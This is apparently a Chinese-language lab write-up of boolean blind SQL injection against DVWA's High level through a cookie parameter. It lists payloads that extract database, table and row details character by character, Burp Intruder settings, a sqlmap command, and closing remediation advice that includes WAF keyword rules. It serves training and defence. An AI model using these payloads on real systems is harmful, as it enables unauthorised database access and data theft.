 # DVWA SQL 盲注 HIgh
# 环境
http://127.0.0.1/dvwa/vulnerabilities/sqli_blind/

# 请求
```http
GET /dvwa/vulnerabilities/sqli_blind/ HTTP/1.1
Host: 127.0.0.1
User-Agent: Mozilla/5.0
Cookie: id=1%27+and+1%3D1%23; PHPSESSID=xxxxxxxxxxxxxxxxxxxx; security=high
Connection: close
```

# Payload
```
1' and 1=1 #     #闭合成功，返回 exists：证明单引号闭合 + # 注释 LIMIT 1 的打法成立
1' and 1=2 #     #恒假返回 MISSING：确认只有 true/false 两种响应，是布尔盲注
1' and length(database())=7 #    #返回 exists → 拼接后 WHERE user_id='1' AND length(database())=7，当前库名长度为 7
1' and ASCII(substr(database(),1,1))=112 #    #逐位猜库名：拼接后 AND ASCII(SUBSTR(database(),1,1))=112，第 1 位是 p
1' and (select count(table_name) from information_schema.tables where table_schema='pikachu')=2 #
#High 没有转义，字符串直接用引号 → 拼接后 AND (SELECT COUNT(table_name) FROM information_schema.tables WHERE table_schema='pikachu')=2，该库有 2 张表
1' and length((select table_name from information_schema.tables where table_schema='pikachu' limit 1,1))=5 #
#LIMIT 1,1 取第二张表名 → 拼接后 AND LENGTH((SELECT table_name ... LIMIT 1,1))=5，第二张表名长度为 5
1' and ASCII(substr((select table_name from information_schema.tables where table_schema='pikachu' limit 1,1),1,1))=117 #
#拼接后 AND ASCII(SUBSTR((SELECT table_name ... LIMIT 1,1),1,1))=117，第二张表名第 1 位是 u，逐位猜出表名 users
1' and (select count(*) from pikachu.users)=5 #
#拼接后 AND (SELECT COUNT(*) FROM pikachu.users)=5，users 表有 5 条记录

```
每猜一位字符就重复 `ASCII(substr(...,n,1))=X`，n 是字符位置，X 从 32~127 遍历，
Burp Intruder 用 Cluster Bomb：位置 1 跑字符位置，位置 2 跑候选字符。

注意：High 没有做转义，payload 里的字符串可以直接用引号（如 `'pikachu'`），
不需要像 Medium 那样用 0x 十六进制绕过；

# 关键响应
```
true : User ID exists in the database.
false: User ID is MISSING from the database.
```

# 总结

- High 与 Medium 的核心区别：注入点从表单参数换到了 **Cookie 的 id**，且 SQL 末尾有 `LIMIT 1`，必须用 `#` 注释。
- 盲注没有数据回显、没有报错，只能通过 true/false 两种响应判断。
- `length` 问长度，`substr` 问第几位是什么字符，`limit` 换行，`count` 问数量。
- High 没有转义，字符串直接用引号写（`'pikachu'`）；Medium 有转义才需要 0x 十六进制绕过。
- 手工跑通后可以再用 `sqlmap --technique=B --cookie="id=1*; security=high"` 提高效率。

# 修复建议

1. **参数化查询（根本修复）**：不要拼接 SQL，用 PDO 预编译占位，id 按整数绑定（Impossible 关卡就是 PDO + 随机 token 的做法）。
2. **输入校验**：id 只允许整数，非整数直接拒绝。
3. **最小权限**：数据库账号只给业务需要的权限，不用 root，不给 DROP、FILE 等高风险权限。
4. **统一响应/错误消息**：exists / missing 用同一文案或统一错误页，减少 true/false 差异；这是纵深防御，不是根本修复。
5. **WAF/日志**：拦截 Cookie 中出现 `union select`、`information_schema`、`substr`、`length`、`#` 等特征并告警，作为额外一层。
